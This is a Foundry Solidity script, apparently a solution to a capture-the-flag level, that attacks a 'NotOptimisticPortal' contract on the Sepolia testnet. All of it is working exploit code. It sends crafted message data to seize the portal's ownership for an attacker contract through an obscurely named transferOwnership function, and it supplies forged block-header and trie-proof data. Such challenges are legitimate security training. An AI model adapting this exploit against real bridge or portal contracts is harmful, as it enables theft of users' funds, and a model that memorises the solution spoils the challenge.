// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Script, console} from "forge-std/Script.sol";
import {NotOptimisticPortal} from "../src/NotOptimisticPortal.sol";

contract AttackScript is Script {
    function run() external {
        // The address of the portal contract on the Sepolia network
        NotOptimisticPortal portal = NotOptimisticPortal(0xCb349A3802De8a82f28D2EE11979736ECB689b09);

        // The address of your deployed Attack contract
        address attackContract = 0x549c8b6132914CB40a539aeA4d8A652E484fE217;

        address[] memory receivers = new address[](2);
        receivers[0] = address(portal);
        receivers[1] = attackContract;

        bytes[] memory messageData = new bytes[](2);
        messageData[0] = abi.encodeWithSignature("transferOwnership_____610165642(address)", attackContract);
        messageData[1] = abi.encodeWithSignature("onMessageReceived(bytes)", hex"f8ffa0ed20f024a9b5b75b1dd37fe6c96b829ed766d78103b3ab8f442f3b2ebbc557b9a01dcc4de8dec75d7aab85b567b6ccd41ad312451b948a7413f0a142fd40d49347940000000000000000000000000000000000000000a0377466d70e80be111c77677f064ab145dbec51595c018c54bfed1896b8fcaa8ca0c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470a0c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a4708800000000000000000184039fd3998401c9c38080845fc630bb80a00000000000000000000000000000000000000000000000000000000000000000880000000000000000");

        NotOptimisticPortal.ProofData memory proofs;
        proofs.stateTrieProof = hex"f86eb86cf86aa120352a47fc6863b89a6b51890ef3c1550d560886c027141d2058ba1e2d4c66d99ab846f8448080a0684336256c2b7b6b52d8ffd629dcbdb9cb95131e45ed01cde028bfac9fd0f16fa0c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470";
        proofs.storageTrieProof = hex"e5a4e3a120d57101a72c27f959b9315f1265a21fd3f10f5d9be035aa5ba4d78f578dc00f6a01";
        proofs.accountStateRlp = hex"f8448080a0684336256c2b7b6b52d8ffd629dcbdb9cb95131e45ed01cde028bfac9fd0f16fa0c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470";
        // --- End of copied data ---

        // Load the private key from an environment variable for security
        uint256 privateKey = vm.envUint("PRIVATE_KEY");
        vm.startBroadcast(privateKey);

        // Send the transaction
        portal.executeMessage(
            0x8888888888888888888888888888888888888888, // _tokenReceiver
            1,             // _amount
            receivers,
            messageData,
            1,             // _salt
            proofs,
            1              // _bufferIndex
        );

        vm.stopBroadcast();
    }
}
